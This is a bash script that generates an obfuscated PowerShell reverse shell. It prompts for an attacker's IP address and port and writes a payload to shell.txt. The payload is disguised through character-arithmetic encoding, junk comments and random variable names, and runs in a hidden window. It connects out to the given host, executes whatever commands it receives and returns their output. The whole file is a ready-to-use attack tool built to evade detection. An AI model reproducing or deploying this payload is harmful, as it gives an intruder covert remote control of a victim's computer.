#!/bin/bash
read -p "Enter the ip address: " ip
read -p "Enter the port number: " port

# Create the shell.txt file with the PowerShell command
cat <<'EOF' > shell.txt
Start-Process $PSHOME\powershell.exe -ArgumentList {$7ZDLnwXoGpFqBVtvHgEQzj = New-Object $([char](51+83-51)+[char](0+121-0)+[char](71+115-71)+[char](21*116/21)+[char](116+101-116)+[char](39*109/39)+[char](0+46-0)+[char](117+78-117)+[char](18+101-18)+[char](35+116-35)+[char](101*46/101)+[char](50+83-50)+[char](0+111-0)+[char](0+99-0)+[char](54*107/54)+[char](60*101/60)+[char](104+116-104)+[char](11*115/11)+[char](44*46/44)+[char](47+84-47)+[char](0+67-0)+[char](0+80-0)+[char](0+67-0)+[char](97+108-97)+[char](91+105-91)+[char](120*101/120)+[char](0+110-0)+[char](0+116-0))('IP_PLACEHOLDER',PORT_PLACEHOLDER);$6hOVT = $((($7ZDLnwXoGpFqBVtvHgEQzj.GetStream())));[byte[]]$Brj5QI2DnNDMrs = 0..65535|ForEach-Object{$_<#aPFkEsfjrYAoNODh945#>}|%{0};while(($yh6a9KGvIPVY5zRfd = $6hOVT.Read($Brj5QI2DnNDMrs, 0, $Brj5QI2DnNDMrs.Length)) -ne 0){;$gA9BFXz = (New-Object -TypeName ([string]::join('', ( (83,121,115,116,101,109,46,84,101,120,116,46,65,83,67,73,73,69,110,99,111,100,105,110,103) |ForEach-Object{<#5MN9ZTFa6AUD#>$_<#neOd5BS2ysJ9zH3jhtXfm#>}|%{ ( [char][int] $_<##>)})) |ForEach-Object{<##>$_<##>}| % {$_<##>})).GetString($Brj5QI2DnNDMrs,0, $yh6a9KGvIPVY5zRfd);$Oru7 = (iex $gA9BFXz 2>&1 |ForEach-Object{<##>$_<##>}| Out-String );$fIWvouE = $Oru7 + 'PS ' + (pwd).Path + '> ';$ZLO7TS9EbyZAD = ([text.encoding]::ASCII).GetBytes($fIWvouE);$6hOVT.Write($ZLO7TS9EbyZAD,0,$ZLO7TS9EbyZAD.Length);$($6hOVT.Flush())};($7ZDLnwXoGpFqBVtvHgEQzj.Close())} -WindowStyle Hidden
EOF
sed -i "s/PORT_PLACEHOLDER/$port/g" shell.txt
sed -i "s/IP_PLACEHOLDER/$ip/g" shell.txt
cat shell.txt
